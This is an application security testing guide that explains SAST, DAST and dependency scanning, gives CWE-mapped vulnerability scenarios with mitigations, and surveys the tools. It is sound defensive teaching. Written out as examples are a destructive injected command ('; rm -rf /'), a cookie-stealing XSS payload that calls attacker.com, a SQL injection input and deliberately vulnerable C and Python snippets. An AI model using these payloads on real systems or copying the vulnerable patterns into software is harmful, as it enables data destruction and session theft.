# Application Security Testing Guide: Static Analysis, Dynamic Analysis & Dependency Scanning

## 1. Executive Summary & Core Concepts

Modern software security relies on a layered approach across the Software Development Life Cycle (SDLC). Relying on a single scanning method leaves critical blind spots. Therefore, engineering and security teams combine three primary automated testing techniques:

| Methodology | Full Name | Approach | When It Runs | What It Finds Best |
| :--- | :--- | :--- | :--- | :--- |
| **SAST** | Static Application Security Testing | **White-box** (scans source code, bytecode, or binaries without running the app) | Early in the SDLC (IDE, Pull Requests, CI build) | Logic flaws, injection sinks, insecure coding patterns, memory management issues |
| **DAST** | Dynamic Application Security Testing | **Black-box** (sends crafted inputs to a running application or API) | Late in the SDLC (Staging, QA, Production-like environments) | Runtime configuration issues, authentication bypasses, live injection, missing security headers |
| **SCA** | Software Composition Analysis | **Dependency/Manifest Inspection** (checks open-source libraries against vulnerability databases) | Continuous (IDE, CI/CD, repository monitoring) | Known CVEs in third-party packages, transitive dependencies, open-source license risks |

---

## 2. Common Vulnerabilities, Scenarios & MITRE CWE Mitigations

The **MITRE Common Weakness Enumeration (CWE)** is the industry-standard dictionary for classifying software weaknesses. Below is a checklist of high-impact vulnerabilities checked during SAST and DAST, paired with realistic code scenarios and MITRE-aligned mitigations.

### A. Buffer Overflow (`CWE-119` / `CWE-120` / `CWE-787`)
* **Definition:** A program writes more data to a fixed-length memory buffer than it can hold, overwriting adjacent memory locations.
* **Scenario:** A C/C++ network service copies a user-supplied username into a 64-byte stack buffer using `strcpy()`. An attacker sends a 200-byte string, overwriting the function's return address and redirecting execution to malicious shellcode.
  ```c
  // Vulnerable Code
  char username[64];
  strcpy(username, user_input); // No bounds checking
  ```
* **MITRE CWE Mitigation:**
  * Replace unsafe functions (`strcpy`, `strcat`, `sprintf`) with bounds-checking equivalents (`strncpy`, `snprintf`).
  * Adopt memory-safe languages (Rust, Go, Java, Python) where possible.
  * Enable compiler-level defenses such as Stack Canaries, ASLR (Address Space Layout Randomization), and DEP/NX (Data Execution Prevention).
* **Best Detected By:** SAST (flags unsafe functions) and Fuzzing/DAST (crashes the running binary).

### B. Integer Overflow or Wraparound (`CWE-190`)
* **Definition:** An arithmetic calculation produces a value too large for the integer data type to store, causing it to "wrap around" to a very small or negative number.
* **Scenario:** An image parser allocates memory based on `width * height * 4` bytes. An attacker supplies a width of `65536` and a height of `65536` on a 32-bit unsigned integer. The multiplication overflows past the 32-bit maximum (`4,294,967,295`) and wraps around to `0`. `malloc(0)` succeeds with a tiny buffer, allowing the attacker to trigger a heap buffer overflow when image data is copied in.
  ```c
  // Vulnerable Code
  unsigned int size = width * height * 4;
  char *buf = malloc(size);
  ```
* **MITRE CWE Mitigation:**
  * Validate input bounds before performing arithmetic operations.
  * Use safe math libraries or compiler built-ins (e.g., `__builtin_mul_overflow` in GCC/Clang) that detect overflow before memory allocation.
  * Perform calculations using wider integer types (e.g., `uint64_t`) and verify against the maximum allowed allocation size.
* **Best Detected By:** SAST (data-flow analysis) and Fuzzing.

### C. Remote Code Execution / Code Injection (`CWE-94` / `CWE-95` / `CWE-78`)
* **Definition:** Untrusted user input is dynamically evaluated as code or passed directly into a system shell command.
* **Scenario (OS Command Injection - `CWE-78`):** A web application allows admins to ping an IP address by concatenating user input into a shell command. An attacker inputs `8.8.8.8; rm -rf /` or a reverse shell payload.
  ```python
  # Vulnerable Code
  import os
  os.system("ping -c 1 " + user_ip)
  ```
* **Scenario (Eval Injection - `CWE-95`):** Passing user input directly into `eval()` in Python, JavaScript, or PHP allows arbitrary code execution.
* **MITRE CWE Mitigation:**
  * Avoid `eval()` and dynamic code execution entirely.
  * Avoid invoking a system shell; use safe APIs that pass arguments as an array (e.g., `subprocess.run(["ping", "-c", "1", ip], shell=False)`).
  * Apply strict **allow-list input validation** (e.g., verify the input matches a strict IPv4 regex).
* **Best Detected By:** SAST (taint tracking from HTTP source to `exec`/`eval` sink) and DAST (time-based or out-of-band probes).

### D. SQL Injection (`CWE-89`)
* **Definition:** Untrusted input alters the logical structure of a database query.
* **Scenario:** A login query concatenates strings: `"SELECT * FROM users WHERE user = '" + user + "' AND pass = '" + pass + "'"`. An attacker enters `admin' --` as the username, commenting out the password check and logging in as an administrator.
* **MITRE CWE Mitigation:**
  * Use **parameterized queries (prepared statements)** or an Object-Relational Mapper (ORM) so user data is strictly separated from SQL syntax.
  * Enforce least-privilege database accounts.
* **Best Detected By:** SAST and DAST.

### E. Cross-Site Scripting / XSS (`CWE-79`)
* **Definition:** Malicious JavaScript is injected into a web application and executed in another user's browser.
* **Scenario:** A comment section renders user input directly into HTML without escaping. An attacker posts `<script>fetch('https://attacker.com/?c='+document.cookie)</script>`, stealing session cookies from anyone viewing the page.
* **MITRE CWE Mitigation:**
  * Apply **context-aware output encoding** before rendering untrusted data into HTML, attributes, or JavaScript.
  * Implement a strict **Content Security Policy (CSP)** header.
  * Use modern frontend frameworks (React, Angular, Vue) that auto-escape by default, and avoid bypass functions like `dangerouslySetInnerHTML`.
* **Best Detected By:** DAST (payload reflection checks) and SAST.

### F. Broken Access Control & SSRF (`CWE-284` / `CWE-918`)
* **Definition:** Users access resources they should not have permission to view (Broken Access Control), or a server is tricked into making HTTP requests to internal services such as `169.254.169.254` cloud metadata endpoints (Server-Side Request Forgery).
* **MITRE CWE Mitigation:**
  * Enforce authorization checks centrally on the server side for every request (deny by default).
  * For SSRF, validate destination URLs against an allow-list and block private/internal IP ranges.
* **Best Detected By:** DAST and manual penetration testing (SAST often struggles with business-logic authorization flaws).

---

## 3. Software & Tools Landscape (Beyond Snyk)

Since **Snyk** covers SAST, SCA, containers, IaC, and DAST, the following are leading industry alternatives categorized by scanning type:

### Static Code Analysis (SAST) Alternatives
* **Semgrep:** Fast, open-source-rooted engine where rules look like the code itself, making it easy for developers to write custom rules for pull requests.
* **SonarQube (Server / Cloud):** Widely used for combining code quality ("code smells"), bugs, and OWASP/CWE security rules with CI/CD quality gates.
* **Checkmarx One:** Enterprise-grade platform covering SAST, SCA, IaC, API security, and DAST with broad language support.
* **Veracode:** Cloud-based suite offering IDE-level SAST, SCA, and DAST with centralized compliance policies.
* **GitHub Advanced Security / GitLab SAST:** Native, low-friction scanners built directly into GitHub Code Scanning and GitLab CI/CD pipelines.
* **Language-Specific Free Tools:** **Bandit** (Python), **ESLint** with security plugins (JavaScript/TypeScript), **CodeSonar** / **Astrée** (C/C++ deep analysis).

### Dynamic Code Analysis (DAST) Alternatives
* **OWASP ZAP (Zed Attack Proxy):** The most popular free, open-source DAST tool for scanning web applications and APIs in CI/CD or locally.
* **Burp Suite (Professional / Enterprise):** The industry standard for manual penetration testing and automated web vulnerability scanning.
* **Bright DAST:** Developer-focused DAST built to validate exploitability on running web apps and APIs directly from CI pipelines.
* **Invicti (formerly Netsparker) / Acunetix:** Enterprise automated web scanners featuring proof-based scanning to reduce false positives.

---

## 4. Dependency Scanning (SCA): How It Works & Tools

Most modern applications consist largely of open-source third-party packages. **Software Composition Analysis (SCA)** tracks these packages—including **transitive dependencies** (the dependencies of your dependencies)—and cross-references them against vulnerability databases like the **NVD (National Vulnerability Database)** and **GitHub Advisory Database**.

### Step-by-Step Guide to Dependency Scanning
1. **Generate a Software Bill of Materials (SBOM):** Use a scanner to parse your project's manifest and lock files (`package-lock.json`, `pom.xml`, `requirements.txt`, `go.mod`, `Cargo.lock`).
2. **Match Against CVE Databases:** Identify exact package versions and flag known CVEs (Common Vulnerabilities and Exposures) along with their **CVSS severity scores**.
3. **Check Reachability (Reduce Noise):** Not every vulnerable library function is actually called by your code. Advanced SCA tools check **reachability** so you prioritize vulnerabilities that are actually exploitable rather than wasting time upgrading unused code paths.
4. **License Compliance Check:** Flag copyleft licenses (e.g., GPL-3.0) that might conflict with commercial distribution policies.
5. **Automate Remediation:** Configure pull request bots to automatically open upgrade PRs when a patched version is released, and enforce CI/CD build breaks on Critical/High CVEs.

### Key Dependency Scanning Tools (Including WhiteSource / Mend)
* **Mend (formerly WhiteSource):** One of the most established enterprise SCA platforms. It scans source repositories, containers, and build artifacts for CVEs and open-source license compliance, offering reachability analysis and automated remediation PRs.
* **Black Duck (formerly Synopsys):** Known for deep SCA and open-source license management, including scanning compiled binaries to identify embedded components.
* **GitHub Dependabot:** Built into GitHub for free; automatically monitors dependency graphs, alerts on vulnerable packages, and opens pull requests to bump versions.
* **OWASP Dependency-Check:** Free, open-source CLI/CI tool that detects publicly disclosed vulnerabilities inside project dependencies (widely used for Java, .NET, JS, and Python).
* **Trivy (Aqua Security):** Fast, open-source all-in-one scanner for file systems, Git repositories, container images, and SBOM generation.
* **Semgrep Supply Chain:** Focuses heavily on reachability analysis to filter out non-exploitable dependency alerts.

---

## 5. Recommended CI/CD Security Pipeline

To operationalize this guide in a real-world engineering team:
1. **IDE / Pre-Commit:** Run lightweight SAST (e.g., Semgrep or SonarLint) and secret scanning before code leaves the developer's laptop.
2. **Pull Request (PR) Gate:** Trigger fast SAST + SCA dependency checks. Block merges only for **High/Critical** newly introduced issues to prevent developer fatigue.
3. **Staging / Nightly Build:** Deploy the app to an isolated staging environment and run automated DAST scans (e.g., OWASP ZAP or Bright DAST) against live endpoints.
4. **Triage & Remediate:** Map every confirmed finding to its **MITRE CWE ID**, prioritize using **CVSS + Reachability**, and feed the fix guidance back to the owning engineering team.